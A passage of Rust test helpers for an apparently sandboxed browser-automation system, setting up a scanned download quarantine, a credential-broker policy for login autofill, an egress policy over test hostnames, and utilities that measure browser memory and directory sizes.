    Arc<MemoryArtifactAuditSink>,
) {
    let downloads_directory = TestDirectory::new();
    let scanner =
        MemoryArtifactScanner::try_new("live-scanner", "1.0", [EICAR.to_vec()]).expect("scanner");
    let artifacts = MemoryArtifactStore::new();
    let artifact_audit = Arc::new(MemoryArtifactAuditSink::new());
    let downloads = BrowserDownloads::new(
        &downloads_directory.0,
        DownloadPolicy::try_new([("tenant-live", "workspace-live", "https://forms.example.com")])
            .expect("download policy"),
        Arc::new(ArtifactDownloadPublisher::new(
            "downloads-live",
            MemoryQuarantineStore::new(),
            scanner.clone(),
            artifacts.clone(),
            SystemClock,
            artifact_audit.clone(),
        )),
        LIVE_MAX_DOWNLOAD,
    )
    .expect("downloads");
    (
        downloads,
        downloads_directory,
        scanner,
        artifacts,
        artifact_audit,
    )
}

pub fn login_scope(field: AutofillField) -> BrokerActionScope {
    BrokerActionScope::new(
        LOGIN_CONNECTION,
        AUTOFILL_CONNECTOR,
        AUTOFILL_ACTION,
        field.resource(),
        LOGIN_ORIGIN,
    )
    .expect("scope")
}

/// The Phase 4 broker pieces, sharing the egress proxy's lease manager.
fn autofill_pipeline(
    manager: &Arc<LeaseManager<MemoryStateStore, SystemClock>>,
) -> (
    Arc<LiveAuthorizer>,
    Arc<LiveLedger>,
    Arc<MemoryBrokerAuditSink>,
    Arc<MemoryApprovalAuditSink>,
) {
    let identity =
        BrokerIdentityScope::new("tenant-live", "workspace-live", "run-live").expect("identity");
    let policy = BrokerPolicy::try_new([
        BrokerRule::new(identity.clone(), login_scope(AutofillField::Username)),
        BrokerRule::new(identity, login_scope(AutofillField::Password)),
    ])
    .expect("policy");
    let catalog = CredentialCatalog::try_new([ApprovedCredential::new(
        "tenant-live",
        LOGIN_CONNECTION,
        AUTOFILL_CONNECTOR,
        "Example login",
    )
    .expect("credential")])
    .expect("catalog");
    let broker_audit = Arc::new(MemoryBrokerAuditSink::new());
    let authorizer = Arc::new(BrokerAuthorizer::with_shared_manager(
        manager.clone(),
        catalog,
        policy,
        broker_audit.clone(),
    ));
    let approval_audit = Arc::new(MemoryApprovalAuditSink::new());
    let ledger = Arc::new(
        ApprovalLedger::open(
            MemoryApprovalStateStore::new(),
            SystemClock,
            approval_audit.clone(),
            Arc::new(
                RevocationRegistry::open(
                    MemoryRevocationStateStore::new(),
                    SystemClock,
                    Arc::new(MemoryRevocationAuditSink::new()),
                )
                .expect("revocations"),
            ),
        )
        .expect("ledger"),
    );
    (authorizer, ledger, broker_audit, approval_audit)
}

pub fn find<'a>(node: &'a SnapshotNode, role: &str, name: &str) -> Option<&'a SnapshotNode> {
    if node.role() == role && node.name() == name {
        return Some(node);
    }
    node.children()
        .iter()
        .find_map(|child| find(child, role, name))
}

pub fn local_site_policy() -> ResolvingPolicy {
    let public: IpAddr = "93.184.215.14".parse().expect("ip");
    let second: IpAddr = "93.184.215.20".parse().expect("ip");
    let private: IpAddr = "10.0.0.5".parse().expect("ip");
    ResolvingPolicy::new(
        SITE_NAMES
            .iter()
            .map(|name| AllowRule::new(name, &[443]).expect("rule"))
            .collect(),
        Arc::new(TableResolver(vec![
            ("forms.example.com", public),
            ("other.example.com", second),
            ("internal.example.com", private),
        ])),
    )
    .expect("policy")
}

/// Idle memory of a browser and every process in its process group, in KiB.
pub struct BrowserMemory {
    /// Summed resident set sizes. Pages shared between processes count once
    /// per process, so this overstates real use: an upper bound.
    pub rss_kib: u64,
    /// Summed proportional set sizes, which split each shared page between
    /// the processes that map it. Only Linux reports it.
    pub pss_kib: Option<u64>,
}

/// Memory of every process in the process groups of the browsers whose
/// command line names `marker` (a profile path component). Chromium runs as
/// its own group leader, so renderers and helpers count.
pub fn browser_memory(marker: &str) -> BrowserMemory {
    let listing = std::process::Command::new("ps")
        .args(["-A", "-o", "pid=,pgid=,rss=,args="])
        .output()
        .expect("ps");
    let rows: Vec<(u32, u32, u64, String)> = String::from_utf8_lossy(&listing.stdout)
        .lines()
        .filter_map(|line| {
            let mut fields = line.split_whitespace();
            let pid = fields.next()?.parse().ok()?;
            let group = fields.next()?.parse().ok()?;
            let rss = fields.next()?.parse().ok()?;
            Some((pid, group, rss, fields.collect::<Vec<_>>().join(" ")))
        })
        .collect();
    let groups: std::collections::BTreeSet<u32> = rows
        .iter()
        .filter(|(pid, group, _rss, args)| pid == group && args.contains(marker))
        .map(|(_pid, group, _rss, _args)| *group)
        .collect();
    let members: Vec<_> = rows
        .iter()
        .filter(|(_pid, group, _rss, _args)| groups.contains(group))
        .collect();
    BrowserMemory {
        rss_kib: members.iter().map(|(_pid, _group, rss, _args)| rss).sum(),
        pss_kib: members
            .iter()
            .map(|(pid, _group, _rss, _args)| proportional_kib(*pid))
            .sum(),
    }
}

/// A process's proportional set size from `/proc/<pid>/smaps_rollup`. A
/// process that has exited since the listing uses nothing; any other failure,
/// including a platform without `/proc`, makes the whole sum unavailable.
fn proportional_kib(pid: u32) -> Option<u64> {
    match fs::read_to_string(format!("/proc/{pid}/smaps_rollup")) {
        Ok(rollup) => rollup.lines().find_map(|line| {
            line.strip_prefix("Pss:")?
                .trim()
                .strip_suffix("kB")?
                .trim()
                .parse()
                .ok()
        }),
        Err(error)
            if error.kind() == std::io::ErrorKind::NotFound
                && fs::metadata("/proc/self/smaps_rollup").is_ok() =>
        {
            Some(0)
        }
        Err(_) => None,
    }
}

/// Bytes of every regular file below `root`, following no links.
pub fn directory_bytes(root: &std::path::Path) -> u64 {
    let mut total = 0;
    let mut pending = vec![root.to_path_buf()];
    while let Some(directory) = pending.pop() {
        for entry in fs::read_dir(&directory).into_iter().flatten().flatten() {
            match entry.file_type() {
                Ok(kind) if kind.is_dir() => pending.push(entry.path()),
                Ok(kind) if kind.is_file() => {
                    total += entry.metadata().map_or(0, |metadata| metadata.len());
                }
                _ => {}
            }
        }
    }
    total
}

pub fn denied(result: Result<String, BrowserError>) -> BrowserErrorCode {
    result.expect_err("action must be denied").code()
}
